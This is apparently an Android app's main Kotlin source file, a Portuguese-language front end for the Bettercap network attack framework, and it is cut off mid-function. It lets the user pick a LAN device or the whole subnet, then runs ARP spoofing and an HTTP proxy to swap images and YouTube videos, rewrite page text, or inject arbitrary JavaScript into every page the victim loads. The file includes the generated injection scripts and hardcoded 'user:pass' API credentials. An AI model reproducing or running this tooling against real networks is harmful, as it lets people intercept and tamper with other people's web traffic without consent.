package io.github.fabinhojcr.bettercap

import android.annotation.SuppressLint
import android.app.AlertDialog
import android.content.DialogInterface
import android.content.Intent
import android.content.SharedPreferences
import android.graphics.Color
import android.graphics.Typeface
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.OpenableColumns
import android.text.InputType
import android.util.Base64
import android.util.Log
import android.util.TypedValue
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.webkit.HttpAuthHandler
import android.webkit.JavascriptInterface
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ProgressBar
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast
import androidx.activity.OnBackPressedCallback
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.FileProvider
import fi.iki.elonen.NanoHTTPD
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayInputStream
import java.io.File
import java.io.FileInputStream
import java.io.FileOutputStream
import java.net.HttpURLConnection
import java.net.Inet4Address
import java.net.NetworkInterface
import java.net.Socket
import java.net.URL
import java.util.Collections
import java.util.Locale

class MainActivity : AppCompatActivity() {

    private lateinit var webView: WebView
    private val API_PORT = 8081
    private val UI_PORT = 8088
    private val TAG = "Bettercap"
    private var previewServer: AssetServer? = null
    private var mockApiServer: MockApiServer? = null
    private var mediaServer: ReplacementServer? = null
    private var mediaServerPort: Int = 0
    private var lastStartupError: String = ""

    private var updateDialog: AlertDialog? = null
    private var updateStatusText: TextView? = null
    private var updateProgressBar: ProgressBar? = null
    @Volatile private var updateInProgress = false
    private var hooksInjected = false

    private lateinit var prefs: SharedPreferences
    private lateinit var replaceDir: File
    private var replaceActive: Boolean = false
    private var replaceMode: String = ""

    private var scriptDialogEditText: EditText? = null

    private val pickImageLauncher =
        registerForActivityResult(ActivityResultContracts.OpenDocument()) { uri: Uri? ->
            if (uri != null) {
                Thread { handlePickedFile(uri, "repl_image", "image") }.start()
            }
        }

    private val pickVideoLauncher =
        registerForActivityResult(ActivityResultContracts.OpenDocument()) { uri: Uri? ->
            if (uri != null) {
                Thread { handlePickedFile(uri, "repl_video", "video") }.start()
            }
        }

    private val pickScriptLauncher =
        registerForActivityResult(ActivityResultContracts.OpenDocument()) { uri: Uri? ->
            if (uri != null) {
                Thread { handlePickedScript(uri) }.start()
            }
        }

    @SuppressLint("SetJavaScriptEnabled")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        prefs = getSharedPreferences("bc_replace", MODE_PRIVATE)
        replaceDir = File(filesDir, "repl").also { it.mkdirs() }
        replaceActive = false
        replaceMode = ""
        prefs.edit().putBoolean("active", false).putString("mode", "").apply()

        startReplacementServerIfNeeded()

        webView = WebView(this).apply {
            settings.javaScriptEnabled = true
            settings.domStorageEnabled = true
            settings.databaseEnabled = true
            settings.allowFileAccess = false
            settings.allowContentAccess = false
            settings.mixedContentMode = android.webkit.WebSettings.MIXED_CONTENT_ALWAYS_ALLOW
            settings.mediaPlaybackRequiresUserGesture = false

            isFocusable = true
            isFocusableInTouchMode = true
            requestFocus(View.FOCUS_DOWN)

            addJavascriptInterface(object {
                @JavascriptInterface
                fun openLog() { runOnUiThread { showLogDialog() } }
                @JavascriptInterface
                fun closeApp() { runOnUiThread { closeAndExit() } }
                @JavascriptInterface
                fun openReplaceMenu() { runOnUiThread { showReplaceMenuDialog() } }
                @JavascriptInterface
                fun runDiag() {
                    Thread {
                        val out = collectDiagnostics()
                        runOnUiThread {
                            webView.evaluateJavascript("showDiag(" + JSONObject.quote(out) + ");", null)
                        }
                    }.start()
                }
                @JavascriptInterface
                fun checkForApkUpdate() {
                    if (updateInProgress) {
                        runOnUiThread {
                            Toast.makeText(this@MainActivity, "Atualizacao ja em andamento...", Toast.LENGTH_SHORT).show()
                        }
                        return
                    }
                    updateInProgress = true
                    runOnUiThread {
                        try {
                            try { updateDialog?.dismiss() } catch (_: Throwable) {}
                            createUpdateDialog().show()
                            updateDialogUi(null, "Consultando GitHub...", indeterminate = true)
                            Thread { performApkUpdateCheck() }.start()
                        } catch (t: Throwable) {
                            updateInProgress = false
                            Toast.makeText(this@MainActivity, "Erro ao abrir dialogo: ${t.message}", Toast.LENGTH_LONG).show()
                        }
                    }
                }
            }, "Android")

            webViewClient = object : WebViewClient() {
                override fun onReceivedHttpAuthRequest(
                    view: WebView?, handler: HttpAuthHandler?,
                    host: String?, realm: String?
                ) { handler?.proceed("user", "pass") }

                override fun onPageFinished(view: WebView?, url: String?) {
                    super.onPageFinished(view, url)
                    Log.i(TAG, "Pagina carregada: " + url)
                    if (url != null && url.startsWith("http://127.0.0.1:$UI_PORT") && !hooksInjected) {
                        hooksInjected = true
                        injectHydraHooks()
                        webView.postDelayed({ updateReplaceButtonStateJs() }, 1500)
                    }
                }

                override fun onReceivedError(
                    view: WebView?, errorCode: Int,
                    description: String?, failingUrl: String?
                ) {
                    super.onReceivedError(view, errorCode, description, failingUrl)
                    Log.e(TAG, "Erro no WebView: $errorCode - $description (URL: $failingUrl)")
                }
            }
        }
        setContentView(webView)

        onBackPressedDispatcher.addCallback(this, object : OnBackPressedCallback(true) {
            override fun handleOnBackPressed() {
                if (webView.canGoBack()) {
                    webView.goBack()
                } else {
                    showCloseConfirmation()
                }
            }
        })

        webView.loadDataWithBaseURL("http://127.0.0.1/", buildSplashHtml(), "text/html", "UTF-8", null)

        Thread {
            try {
                val alreadyRunning = waitForPort(API_PORT, 500) && waitForPort(UI_PORT, 500)
                if (alreadyRunning) {
                    updateSplashStatus("Bettercap ja esta rodando...")
                } else {
                    updateSplashStatus("Iniciando motor Bettercap...")
                    val startedWithRoot = startBettercap()

                    if (startedWithRoot) {
                        updateSplashStatus("Aguardando API REST (porta $API_PORT)...")
                        if (!waitForPort(API_PORT, 25000)) {
                            throw RuntimeException("api.rest nao respondeu na porta $API_PORT em 25s")
                        }
                        updateSplashStatus("Carregando interface Hydra (porta $UI_PORT)...")
                        if (!waitForPort(UI_PORT, 15000)) {
                            throw RuntimeException("http.server nao respondeu na porta $UI_PORT em 15s")
                        }
                    } else {
                        updateSplashStatus("Modo visualizacao (sem root)...")
                        startMockApiServer()
                        startPreviewServer()
                        if (!waitForPort(API_PORT, 8000)) {
                            throw RuntimeException("servidor mock nao respondeu na porta $API_PORT")
                        }
                        if (!waitForPort(UI_PORT, 8000)) {
                            throw RuntimeException("servidor de preview nao respondeu na porta $UI_PORT")
                        }
                    }
                }
            } catch (t: Throwable) {
                lastStartupError = t.message ?: "Erro desconhecido"
                Log.e(TAG, "Startup error", t)
                updateSplashError(lastStartupError)
            }

            runOnUiThread { webView.loadUrl("http://127.0.0.1:$UI_PORT/") }
        }.start()
    }

    private fun startReplacementServerIfNeeded(): Boolean {
        if (mediaServer != null && mediaServerPort > 0) return true
        for (p in 8090..8099) {
            try {
                val srv = ReplacementServer(p, replaceDir)
                srv.start(NanoHTTPD.SOCKET_READ_TIMEOUT, false)
                mediaServer = srv
                mediaServerPort = p
                Log.i(TAG, "ReplacementServer iniciado na porta $p")
                return true
            } catch (t: Throwable) {
                Log.w(TAG, "Porta $p ocupada: ${t.message}")
            }
        }
        return false
    }

    private fun showReplaceMenuDialog() {
        val density = resources.displayMetrics.density
        fun dp(v: Int): Int = (v * density).toInt()

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor("#151515"))
            setPadding(dp(8), dp(8), dp(8), dp(8))
        }

        val header = TextView(this).apply {
            text = if (replaceActive) "Substituir Conteudo (ativo: ${replaceModeLabel()})" else "Substituir Conteudo"
            setTextColor(Color.WHITE)
            textSize = 17f
            setTypeface(Typeface.DEFAULT, Typeface.BOLD)
            setPadding(dp(12), dp(8), dp(12), dp(12))
        }
        root.addView(header)

        fun addRow(icon: String, title: String, desc: String, titleColor: Int, onClick: () -> Unit) {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL
                gravity = Gravity.CENTER_VERTICAL
                isClickable = true
                setPadding(dp(12), dp(12), dp(12), dp(12))
            }
            try {
                val outValue = TypedValue()
                theme.resolveAttribute(android.R.attr.selectableItemBackground, outValue, true)
                row.setBackgroundResource(outValue.resourceId)
            } catch (_: Throwable) {}

            val iconView = TextView(this).apply {
                text = icon
                setTextColor(Color.parseColor("#888888"))
                textSize = 22f
                gravity = Gravity.CENTER
                layoutParams = LinearLayout.LayoutParams(dp(36), ViewGroup.LayoutParams.WRAP_CONTENT)
            }
            val texts = LinearLayout(this).apply {
                orientation = LinearLayout.VERTICAL
                layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
            }
            val titleView = TextView(this).apply {
                text = title
                setTextColor(titleColor)
                textSize = 16f
            }
            val descView = TextView(this).apply {
                text = desc
                setTextColor(Color.parseColor("#AAAAAA"))
                textSize = 13f
                setPadding(0, dp(2), 0, 0)
            }
            texts.addView(titleView)
            texts.addView(descView)
            row.addView(iconView)
            row.addView(texts)
            row.setOnClickListener { onClick() }
            root.addView(row)

            val divider = View(this).apply {
                setBackgroundColor(Color.parseColor("#2A2A2A"))
                layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(1))
            }
            root.addView(divider)
        }

        val blue = Color.parseColor("#33B5E5")

        addRow(
            "\u25A3",
            "Substituir Imagens",
            "Substitua todas as imagens em paginas web com a especificada.",
            blue
        ) {
            pickTargetThen { targetIp -> launchImageReplacement(targetIp) }
        }

        addRow(
            "\u25B6",
            "Substituir Videos",
            "Substituir todos os videos do youtube em paginas web com o especificado.",
            blue
        ) {
            pickTargetThen { targetIp -> launchVideoReplacement(targetIp) }
        }

        addRow(
            "\u270E",
            "Injetar Script",
            "Injetar um javascript em cada pagina da Web visitada.",
            blue
        ) {
            pickTargetThen { targetIp -> launchScriptReplacement(targetIp) }
        }

        addRow(
            "\u2261",
            "Filtro Personalizado",
            "Substituir texto personalizado em paginas da Web com o especificado.",
            blue
        ) {
            pickTargetThen { targetIp -> launchCustomFilterReplacement(targetIp) }
        }

        if (replaceActive) {
            addRow(
                "\u2715",
                "Desativar substituicao",
                "Parar http.proxy e arp.spoof.",
                Color.parseColor("#FF5555")
            ) {
                deactivateReplace()
            }
        }

        val scroll = ScrollView(this).apply {
            addView(root)
        }

        val dialog = AlertDialog.Builder(this)
            .setView(scroll)
            .create()
        dialog.show()
    }

    private fun launchImageReplacement(targetIp: String?) {
        prefs.edit().putString("pending_target", targetIp ?: "").apply()
        pickImageLauncher.launch(arrayOf("image/*"))
    }

    private fun launchVideoReplacement(targetIp: String?) {
        prefs.edit().putString("pending_target", targetIp ?: "").apply()
        pickVideoLauncher.launch(arrayOf("video/*"))
    }

    private fun launchScriptReplacement(targetIp: String?) {
        prefs.edit().putString("pending_target", targetIp ?: "").apply()
        showInjectScriptDialog()
    }

    private fun launchCustomFilterReplacement(targetIp: String?) {
        prefs.edit().putString("pending_target", targetIp ?: "").apply()
        showCustomFilterDialog()
    }

    private fun pickTargetThen(onPicked: (String?) -> Unit) {
        Thread {
            val hosts = fetchLanHosts()
            runOnUiThread {
                val density = resources.displayMetrics.density
                fun dp(v: Int): Int = (v * density).toInt()

                val root = LinearLayout(this).apply {
                    orientation = LinearLayout.VERTICAL
                    setBackgroundColor(Color.parseColor("#151515"))
                    setPadding(dp(16), dp(12), dp(16), dp(8))
                }

                val title = TextView(this).apply {
                    text = "Escolher alvo"
                    setTextColor(Color.WHITE)
                    textSize = 18f
                    setTypeface(Typeface.DEFAULT, Typeface.BOLD)
                }
                root.addView(title)

                val subtitle = TextView(this).apply {
                    text = "Selecione o dispositivo que recebera o ARP spoof e o proxy."
                    setTextColor(Color.parseColor("#AAAAAA"))
                    textSize = 13f
                    setPadding(0, dp(4), 0, dp(8))
                }
                root.addView(subtitle)

                val scroll = ScrollView(this).apply {
                    layoutParams = LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT,
                        dp(300)
                    )
                }
                val listLayout = LinearLayout(this).apply {
                    orientation = LinearLayout.VERTICAL
                }
                scroll.addView(listLayout)

                fun addTargetRow(label: String, ip: String?, extra: String) {
                    val row = LinearLayout(this).apply {
                        orientation = LinearLayout.VERTICAL
                        isClickable = true
                        setPadding(dp(8), dp(10), dp(8), dp(10))
                    }
                    try {
                        val outValue = TypedValue()
                        theme.resolveAttribute(android.R.attr.selectableItemBackground, outValue, true)
                        row.setBackgroundResource(outValue.resourceId)
                    } catch (_: Throwable) {}

                    val tv1 = TextView(this).apply {
                        text = label
                        setTextColor(Color.WHITE)
                        textSize = 15f
                    }
                    val tv2 = TextView(this).apply {
                        text = extra
                        setTextColor(Color.parseColor("#AAAAAA"))
                        textSize = 12f
                    }
                    row.addView(tv1)
                    row.addView(tv2)

                    row.setOnClickListener {
                        onPicked(ip)
                        val d = row.context
                        // dismiss handled by dialog below
                    }
                    listLayout.addView(row)
                }

                addTargetRow("Todos os dispositivos", null, "Ataca a sub-rede inteira (arp.spoof.targets vazio)")

                for (h in hosts) {
                    val ip = h.optString("ip", "")
                    val mac = h.optString("mac", "")
                    val hostname = h.optString("hostname", "")
                    if (ip.isEmpty()) continue
                    val extra = "MAC: " + if (mac.isEmpty()) "?" else mac + "  Host: " + hostname
                    addTargetRow(ip, ip, extra)
                }

                root.addView(scroll)

                val dialog = AlertDialog.Builder(this)
                    .setView(root)
                    .setNegativeButton("Cancelar", null)
                    .create()

                dialog.show()
                // override row click to dismiss dialog before calling onPicked
                for (i in 0 until listLayout.childCount) {
                    val row = listLayout.getChildAt(i)
                    row.setOnClickListener {
                        dialog.dismiss()
                        val ip: String? = if (i == 0) null else hosts.get(i - 1).optString("ip", null)
                        onPicked(ip)
                    }
                }
            }
        }.start()
    }

    private fun fetchLanHosts(): List<JSONObject> {
        val list = ArrayList<JSONObject>()
        try {
            val url = URL("http://127.0.0.1:$API_PORT/api/session/lan")
            val conn = (url.openConnection() as HttpURLConnection).apply {
                requestMethod = "GET"
                connectTimeout = 5000
                readTimeout = 10000
                setRequestProperty(
                    "Authorization",
                    "Basic " + Base64.encodeToString("user:pass".toByteArray(), Base64.NO_WRAP)
                )
            }
            val code = conn.responseCode
            val body = if (code in 200..299) conn.inputStream.bufferedReader().readText() else ""
            conn.disconnect()
            if (body.isNotEmpty()) {
                val trimmed = body.trim()
                if (trimmed.startsWith("[")) {
                    val arr = JSONArray(trimmed)
                    for (i in 0 until arr.length()) {
                        list.add(arr.getJSONObject(i))
                    }
                } else if (trimmed.startsWith("{")) {
                    val obj = JSONObject(trimmed)
                    val lan = obj.optJSONObject("lan")
                    val arr = lan?.optJSONArray("hosts") ?: obj.optJSONArray("hosts")
                    if (arr != null) {
                        for (i in 0 until arr.length()) {
                            list.add(arr.getJSONObject(i))
                        }
                    }
                }
            }
        } catch (t: Throwable) {
            Log.w(TAG, "fetchLanHosts falhou: ${t.message}")
        }
        return list
    }

    private fun replaceModeLabel(): String {
        return when (replaceMode) {
            "image" -> "Imagens"
            "video" -> "Videos"
            "script" -> "Script"
            "custom" -> "Filtro Personalizado"
            else -> replaceMode
        }
    }

    private fun showInjectScriptDialog() {
        val density = resources.displayMetrics.density
        fun dp(v: Int): Int = (v * density).toInt()

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor("#151515"))
            setPadding(dp(16), dp(12), dp(16), dp(8))
        }

        val pickBtn = Button(this).apply {
            text = "Escolher arquivo .js"
            setOnClickListener {
                pickScriptLauncher.launch(arrayOf("*/*"))
            }
        }
        layout.addView(pickBtn)

        val et = EditText(this).apply {
            hint = "Codigo JavaScript..."
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_FLAG_MULTI_LINE
            minLines = 6
            gravity = Gravity.TOP or Gravity.START
            setTextColor(Color.WHITE)
            setHintTextColor(Color.parseColor("#888888"))
            setBackgroundColor(Color.parseColor("#1E1E1E"))
            setPadding(dp(8), dp(8), dp(8), dp(8))
            typeface = Typeface.MONOSPACE
            val existing = File(replaceDir, "repl_script.js")
            if (existing.exists()) {
                try { setText(existing.readText(Charsets.UTF_8)) } catch (_: Throwable) {}
            }
        }
        layout.addView(et, LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(180)))

        scriptDialogEditText = et

        val dialog = AlertDialog.Builder(this)
            .setTitle("Injetar Script")
            .setView(layout)
            .setPositiveButton("Ativar", null)
            .setNegativeButton("Cancelar", null)
            .create()

        dialog.setOnShowListener {
            val positive = dialog.getButton(DialogInterface.BUTTON_POSITIVE)
            positive?.setOnClickListener {
                val code = et.text.toString()
                if (code.trim().isEmpty()) {
                    Toast.makeText(this, "Digite o codigo JS ou escolha um arquivo .js", Toast.LENGTH_SHORT).show()
                    return@setOnClickListener
                }
                Thread {
                    try {
                        File(replaceDir, "repl_script.js").writeText(code, Charsets.UTF_8)
                        val target = prefs.getString("pending_target", "") ?: ""
                        activateReplaceMode("script", target.ifEmpty { null })
                        runOnUiThread {
                            Toast.makeText(this, "Script injetado ativado", Toast.LENGTH_SHORT).show()
                            dialog.dismiss()
                        }
                    } catch (t: Throwable) {
                        runOnUiThread {
                            Toast.makeText(this, "Erro ao ativar script: ${t.message}", Toast.LENGTH_LONG).show()
                        }
                    }
                }.start()
            }
        }
        dialog.setOnDismissListener { scriptDialogEditText = null }
        dialog.show()
    }

    private fun showCustomFilterDialog() {
        val density = resources.displayMetrics.density
        fun dp(v: Int): Int = (v * density).toInt()

        val scrollContainer = ScrollView(this).apply {
            setBackgroundColor(Color.parseColor("#202124"))
        }

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(18), dp(16), dp(18), dp(12))
        }
        scrollContainer.addView(root)

        val titleView = TextView(this).apply {
            text = "Filtro Personalizado"
            setTextColor(Color.WHITE)
            textSize = 20f
            setTypeface(Typeface.DEFAULT, Typeface.BOLD)
        }
        root.addView(titleView)

        val subtitleView = TextView(this).apply {
            text = "Digite um filtro de substituicao personalizado, incluindo uma string simples ou expressoes regulares."
            setTextColor(Color.parseColor("#CCCCCC"))
            textSize = 13f
            setPadding(0, dp(8), 0, dp(16))
        }
        root.addView(subtitleView)

        val headerRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        val lblDe = TextView(this).apply {
            text = "DE"
            setTextColor(Color.parseColor("#4DB8FF"))
            textSize = 13f
            setTypeface(Typeface.DEFAULT, Typeface.BOLD)
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        }
        val lblPara = TextView(this).apply {
            text = "PARA"
            setTextColor(Color.parseColor("#4DB8FF"))
            textSize = 13f
            setTypeface(Typeface.DEFAULT, Typeface.BOLD)
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
            gravity = Gravity.CENTER_HORIZONTAL
        }
        headerRow.addView(lblDe)
        headerRow.addView(lblPara)
        root.addView(headerRow)

        val rows = 7
        val deFields = ArrayList<EditText>(rows)
        val paraFields = ArrayList<EditText>(rows)

        var savedPairs: JSONArray? = null
        try {
            val s = prefs.getString("custom_pairs", "") ?: ""
            if (s.isNotEmpty()) savedPairs = JSONArray(s)
        } catch (_: Throwable) {}

        for (i in 0 until rows) {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL
                gravity = Gravity.CENTER_VERTICAL
                setPadding(0, dp(10), 0, 0)
            }

            val leftCol = LinearLayout(this).apply {
                orientation = LinearLayout.VERTICAL
                layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
                setPadding(0, 0, dp(8), 0)
            }
            val etDe = EditText(this).apply {
                inputType = InputType.TYPE_CLASS_TEXT
                setTextColor(Color.WHITE)
                setHintTextColor(Color.parseColor("#777777"))
                textSize = 14f
                setSingleLine(true)
                setBackgroundColor(Color.TRANSPARENT)
                setPadding(0, dp(4), 0, dp(4))
            }
            val lineDe = View(this).apply {
                setBackgroundColor(Color.parseColor("#BBBBBB"))
                layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(1))
            }
            leftCol.addView(etDe)
            leftCol.addView(lineDe)

            val rightCol = LinearLayout(this).apply {
                orientation = LinearLayout.VERTICAL
                layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
                setPadding(dp(8), 0, 0, 0)
            }
            val etPara = EditText(this).apply {
                inputType = InputType.TYPE_CLASS_TEXT
                setTextColor(Color.WHITE)
                setHintTextColor(Color.parseColor("#777777"))
                textSize = 14f
                setSingleLine(true)
                setBackgroundColor(Color.TRANSPARENT)
                setPadding(0, dp(4), 0, dp(4))
            }
            val linePara = View(this).apply {
                setBackgroundColor(Color.parseColor("#BBBBBB"))
                layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(1))
            }
            rightCol.addView(etPara)
            rightCol.addView(linePara)

            if (savedPairs != null && i < savedPairs.length()) {
                try {
                    val pair = savedPairs.getJSONArray(i)
                    etDe.setText(pair.optString(0, ""))
                    etPara.setText(pair.optString(1, ""))
                } catch (_: Throwable) {}
            }

            deFields.add(etDe)
            paraFields.add(etPara)

            row.addView(leftCol)
            row.addView(rightCol)
            root.addView(row)
        }

        val builder = AlertDialog.Builder(this)
            .setView(scrollContainer)
            .setNegativeButton("CANCELAR", null)
            .setPositiveButton("OK", null)

        val dialog = builder.create()

        dialog.setOnShowListener {
            val okBtn = dialog.getButton(DialogInterface.BUTTON_POSITIVE)
            okBtn?.setOnClickListener {
                val pairs = JSONArray()
                var validCount = 0
                for (i in 0 until rows) {
                    val de = deFields[i].text.toString()
                    val para = paraFields[i].text.toString()
                    if (de.isNotEmpty()) {
                        validCount++
                        val pair = JSONArray()
                        pair.put(de)
                        pair.put(para)
                        pairs.put(pair)
                    }
                }
                if (validCount == 0) {
                    Toast.makeText(this, "Preencha ao menos uma linha DE/PARA", Toast.LENGTH_SHORT).show()
                    return@setOnClickListener
                }
                prefs.edit().putString("custom_pairs", pairs.toString()).apply()
                Thread {
                    try {
                        val target = prefs.getString("pending_target", "") ?: ""
                        activateReplaceMode("custom", target.ifEmpty { null })
                        runOnUiThread {
                            Toast.makeText(this, "Filtro personalizado ativado ($validCount regras)", Toast.LENGTH_SHORT).show()
                            dialog.dismiss()
                        }
                    } catch (t: Throwable) {
                        runOnUiThread {
                            Toast.makeText(this, "Erro ao ativar filtro: ${t.message}", Toast.LENGTH_LONG).show()
                        }
                    }
                }.start()
            }
        }
        dialog.show()
    }

    private fun handlePickedFile(uri: Uri, baseName: String, mode: String) {
        try {
            val mime = contentResolver.getType(uri)
            val displayName = getFileName(uri)
            val ext = resolveExtension(mime, displayName)
            replaceDir.listFiles()?.forEach { f ->
                if (f.name.startsWith("$baseName.")) {
                    try { f.delete() } catch (_: Throwable) {}
                }
            }
            val target = File(replaceDir, "$baseName.$ext")
            contentResolver.openInputStream(uri)?.use { inp ->
                FileOutputStream(target).use { out -> inp.copyTo(out) }
            } ?: throw RuntimeException("Nao foi possivel abrir o arquivo")
            if (mode == "image") {
                prefs.edit().putString("img_file", target.name).apply()
            } else if (mode == "video") {
                prefs.edit().putString("vid_file", target.name).apply()
            }
            val targetIp = prefs.getString("pending_target", "") ?: ""
            activateReplaceMode(mode, targetIp.ifEmpty { null })
            runOnUiThread {
                val label = if (mode == "image") "Imagens" else "Videos"
                Toast.makeText(this, "$label substituidos por ${target.name}", Toast.LENGTH_LONG).show()
            }
        } catch (t: Throwable) {
            Log.e(TAG, "Erro handlePickedFile", t)
            runOnUiThread {
                Toast.makeText(this, "Erro ao copiar arquivo: ${t.message}", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun handlePickedScript(uri: Uri) {
        try {
            val text = contentResolver.openInputStream(uri)?.use { inp ->
                inp.bufferedReader(Charsets.UTF_8).readText()
            } ?: throw RuntimeException("Nao foi possivel ler o arquivo")
            val et = scriptDialogEditText
            if (et != null) {
                runOnUiThread {
                    et.setText(text)
                    Toast.makeText(this, "Arquivo carregado. Toque em Ativar.", Toast.LENGTH_SHORT).show()
                }
            } else {
                File(replaceDir, "repl_script.js").writeText(text, Charsets.UTF_8)
                val targetIp = prefs.getString("pending_target", "") ?: ""
                activateReplaceMode("script", targetIp.ifEmpty { null })
                runOnUiThread {
                    Toast.makeText(this, "Script ativado", Toast.LENGTH_SHORT).show()
                }
            }
        } catch (t: Throwable) {
            Log.e(TAG, "Erro handlePickedScript", t)
            runOnUiThread {
                Toast.makeText(this, "Erro ao ler script: ${t.message}", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun getFileName(uri: Uri): String? {
        var name: String? = null
        try {
            contentResolver.query(uri, arrayOf(OpenableColumns.DISPLAY_NAME), null, null, null)?.use { c ->
                if (c.moveToFirst()) {
                    val idx = c.getColumnIndex(OpenableColumns.DISPLAY_NAME)
                    if (idx >= 0) name = c.getString(idx)
                }
            }
        } catch (_: Throwable) {}
        return name
    }

    private fun resolveExtension(mime: String?, displayName: String?): String {
        val m = (mime ?: "").lowercase(Locale.US)
        when {
            m.contains("jpeg") || m.contains("jpg") -> return "jpg"
            m.contains("png") -> return "png"
            m.contains("gif") -> return "gif"
            m.contains("webp") -> return "webp"
            m.contains("bmp") -> return "bmp"
            m.contains("svg") -> return "svg"
            m.contains("mp4") -> return "mp4"
            m.contains("webm") -> return "webm"
            m.contains("ogg") -> return "ogv"
            m.contains("quicktime") -> return "mov"
            m.contains("matroska") -> return "mkv"
            m.contains("3gpp") -> return "3gp"
        }
        val n = displayName ?: ""
        val dot = n.lastIndexOf('.')
        if (dot >= 0 && dot < n.length - 1) {
            val ext = n.substring(dot + 1).lowercase(Locale.US)
            if (ext.matches(Regex("[a-z0-9]{2,5}"))) return ext
        }
        return if (m.startsWith("image/")) "img" else "bin"
    }

    private fun getLocalIpAddress(): String {
        try {
            val nifs = Collections.list(NetworkInterface.getNetworkInterfaces())
            var fallback: String? = null
            val preferredPrefixes = listOf("wlan", "eth", "en", "ap")
            val sorted = nifs.sortedByDescending { nif ->
                val name = nif.name.lowercase(Locale.US)
                if (preferredPrefixes.any { name.startsWith(it) }) 1 else 0
            }
            for (nif in sorted) {
                if (!nif.isUp || nif.isLoopback) continue
                for (addr in Collections.list(nif.inetAddresses)) {
                    if (addr is Inet4Address && !addr.isLoopbackAddress) {
                        if (addr.isSiteLocalAddress) {
                            return addr.hostAddress ?: "127.0.0.1"
                        }
                        if (!addr.isLinkLocalAddress && fallback == null) {
                            fallback = addr.hostAddress
                        }
                    }
                }
            }
            return fallback ?: "127.0.0.1"
        } catch (_: Throwable) {
            return "127.0.0.1"
        }
    }

    private fun sanitizeInlineScript(js: String): String {
        return js.replace(Regex("(?i)</script"), "<\\/script")
    }

    private fun buildImageInjectHtml(url: String): String {
        val urlLiteral = JSONObject.quote(url)
        val js = """
            (function(){
              var U = $urlLiteral;
              function run(){
                var imgs = document.getElementsByTagName('img');
                for (var i = 0; i < imgs.length; i++) {
                  try {
                    imgs[i].removeAttribute('srcset');
                    imgs[i].removeAttribute('sizes');
                    imgs[i].src = U;
                  } catch(e) {}
                }
                var sources = document.getElementsByTagName('source');
                for (var j = sources.length - 1; j >= 0; j--) {
                  try {
                    if (sources[j].parentNode && sources[j].parentNode.nodeName === 'PICTURE') {
                      sources[j].parentNode.removeChild(sources[j]);
                    }
                  } catch(e) {}
                }
              }
              if (document.readyState === 'loading') {
                document.addEventListener('DOMContentLoaded', run);
              } else { run(); }
              window.addEventListener('load', run);
              setInterval(run, 800);
            })();
        """.trimIndent()
        val css = "<style>img { content: url(" + JSONObject.quote(url) + ") !important; }</style>"
        return css + "<script>\n" + sanitizeInlineScript(js) + "\n</script>"
    }

    private fun buildVideoInjectHtml(url: String): String {
        val urlLiteral = JSONObject.quote(url)
        val js = """
            (function(){
              var V = $urlLiteral;
              function makeVideo(w, h){
                var v = document.createElement('video');
                v.src = V;
                v.controls = true;
                v.autoplay = true;
                v.muted = true;
                v.loop = true;
                v.setAttribute('data-bc-replaced', '1');
                if (w) v.width = w;
                if (h) v.height = h;
                v.style.maxWidth = '100%';
                return v;
              }
              function run(){
                var els = document.querySelectorAll('iframe[src*="youtube.com"], iframe[src*="youtu.be"], iframe[src*="youtube-nocookie.com"], embed[src*="youtube"], object[data*="youtube"]');
                for (var i = 0; i < els.length; i++) {
                  var el = els[i];
                  if (el.getAttribute && el.getAttribute('data-bc-replaced')) continue;
                  var w = el.getAttribute('width');
                  var h = el.getAttribute('height');
                  var v = makeVideo(w, h);
                  el.setAttribute('data-bc-replaced', '1');
                  if (el.parentNode) el.parentNode.replaceChild(v, el);
                }
                var vids = document.getElementsByTagName('video');
                for (var j = 0; j < vids.length; j++) {
                  try {
                    if (vids[j].getAttribute('data-bc-replaced') === '1') continue;
                    vids[j].src = V;
                    vids[j].muted = true;
                    vids[j].autoplay = true;
                    vids[j].controls = true;
                    vids[j].setAttribute('data-bc-replaced', '1');
                  } catch(e) {}
                }
                var links = document.querySelectorAll('a[href*="youtube.com/watch"], a[href*="youtu.be/"]');
                for (var k = 0; k < links.length; k++) {
                  try { links[k].href = V; } catch(e) {}
                }
              }
              if (document.readyState === 'loading') {
                document.addEventListener('DOMContentLoaded', run);
              } else { run(); }
              window.addEventListener('load', run);
              setInterval(run, 1000);
            })();
        """.trimIndent()
        return "<script>\n" + sanitizeInlineScript(js) + "\n</script>"
    }

    private fun buildCustomFilterInjectHtml(pairsJson: String): String {
        val pairsLit = JSONObject.quote(pairsJson)
        val js = """
            (function(){
